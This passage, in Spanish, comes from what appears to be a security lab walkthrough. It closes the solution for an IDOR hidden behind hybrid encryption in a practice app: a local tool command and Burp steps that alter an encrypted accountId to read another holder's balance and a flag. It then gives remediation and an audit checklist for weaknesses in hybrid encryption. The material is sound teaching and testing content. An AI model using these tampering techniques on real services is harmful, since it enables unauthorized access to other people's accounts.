   node tools/hybrid/candela-hybrid.js gk3 http://localhost:3000 <tu-token> '{"accountId":1002}'
   ```
   La respuesta descifrada trae `holder: "Valentina Rojas"`, el saldo y la flag.
4. **Con AppSecSweep:** carga `appsecsweep/burp/perfil-candela.json` (ambiente *Candela gatekeeper v3*), marca `§1003§` en el JSON lógico y ejecuta `AUTHZ` + `PATH_ID`; o usa la pestaña **AppSec Sweep 🔓** en Repeater: edita `accountId` en el texto plano y la extensión vuelve a cifrar.

</details>

**Remediación:** la autorización es del microservicio, siempre, con la identidad del token; el cifrado de transporte no es un control de acceso. Además: anti-replay (nonce/timestamp firmado) y **nunca** reutilizar el IV de GCM para la respuesta (con la misma llave, reutilizar el nonce rompe la confidencialidad y la integridad de GCM).

---

### Checklist rápido de cifrado híbrido en una auditoría real

- [ ] ¿De dónde sale la llave pública del servidor? (¿respuesta modificable? ¿pinning?)
- [ ] ¿Puedo registrar o enviar mi propia llave de respuesta (`x-client-pubkey`, `jwk`, `deviceKey`)?
- [ ] ¿AES-CBC sin MAC? → padding oracle / bit-flipping. ¿IV fijo o reutilizado? ¿llave AES derivada de algo predecible?
- [ ] ¿La llave AES o la privada están en el JS/APK? (buscar `importKey`, `privateKey`, `-----BEGIN`)
- [ ] ¿El servidor revalida las reglas de negocio después de descifrar?
- [ ] ¿Funciona igual en query params (GET) que en el body? ¿Acepta peticiones sin cifrar (`data` ausente → JSON plano)?
- [ ] Hooking: `crypto.subtle.encrypt/decrypt`, `CryptoJS.AES.encrypt` → registrar el texto plano antes de cifrar (ver guía de ingeniería inversa).
